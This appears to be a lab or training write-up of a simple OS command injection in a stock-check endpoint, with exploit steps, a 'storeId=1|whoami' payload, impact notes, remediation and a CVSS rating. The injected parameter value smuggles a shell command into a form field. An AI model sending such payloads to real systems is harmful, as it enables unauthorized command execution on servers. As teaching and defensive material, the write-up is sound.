# Title: OS Command Injection, Simple Case

# **Description**

The application's stock-check feature passes user-supplied parameters directly into a shell command on the server without sanitization. The backend constructs a command resembling:

```
stockcheck.pl [productId] [storeId]
```

Because the `storeId` value is concatenated into the shell invocation without escaping, an attacker can append a pipe (`|`) followed by an arbitrary OS command. The shell interprets the pipe as a command separator and executes the injected command in the same process context as the web application.

This is the most direct form of OS command injection — the injected command's output is returned inline in the HTTP response, making it trivially exploitable without any blind techniques.

# **Steps to Exploit**

1. Navigate to any product page and click **Check stock**.
2. Intercept the resulting POST request to `/stock` in Burp Suite and send it to Repeater.
3. Locate the `storeId` parameter in the POST body.
4. Append a pipe character and the `whoami` command: `storeId=1|whoami`.
5. Send the request and observe the output of `whoami` printed directly in the HTTP 200 response body.

# **Proof of Concept**

**Original POST body:**

```
productId=1&storeId=1
```

**Injected POST body:**

```
productId=1&storeId=1|whoami
```

**Shell command executed by the server:**

```bash
stockcheck.pl 1 1|whoami
# Shell interprets: stockcheck.pl 1 1  →  then pipes stdout to  →  whoami
# whoami output is returned in the HTTP response
```

**Screenshot – HTTP 200 response displaying the OS username from the injected `whoami` command:**

![Response showing command output](<images/OS command injection, simple case.png>)

# **Impact**

- Arbitrary OS command execution in the context of the web server process.
- Full disclosure of the server's OS user identity, hostname, and environment.
- Trivial escalation to reading sensitive files (`/etc/passwd`, app config, credentials).
- Potential for establishing a reverse shell and full server compromise.
- Any data stored on the server — including databases, keys, and source code — is accessible to the attacker.

# **Mitigation / Remediation**

1. Never pass user-controlled input to shell commands. Rewrite the stock check functionality to use a direct API call or library without shell invocation.
2. If shell execution is unavoidable, use language-level safe APIs that accept arguments as arrays rather than a single string (e.g., Python's `subprocess.run([cmd, arg1, arg2])` instead of `shell=True`).
3. Allowlist the expected format of `storeId` and `productId` (digits only) and reject any input that deviates before passing it downstream.
4. Run the web application under a dedicated low-privilege OS user with no shell access and no write permissions outside its working directory.
5. Implement a WAF rule detecting shell metacharacters (`|`, `;`, `&`, `` ` ``, `$()`) in POST parameters.

# **CVSS Score**

CVSS v3.1 Score: **9.8 (Critical)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploitable via a standard HTTP POST request with no physical access |
| Attack Complexity | Low | No race conditions, timing constraints, or chaining required |
| Privileges Required | None | Stock check is available to all unauthenticated visitors |
| User Interaction | None | Entirely attacker-driven |
| Scope | Unchanged | Impact confined to the server hosting the application |
| Confidentiality | High | Arbitrary file read and environment disclosure |
| Integrity | High | Arbitrary file write and system modification possible |
| Availability | High | Attacker can kill processes or exhaust resources |
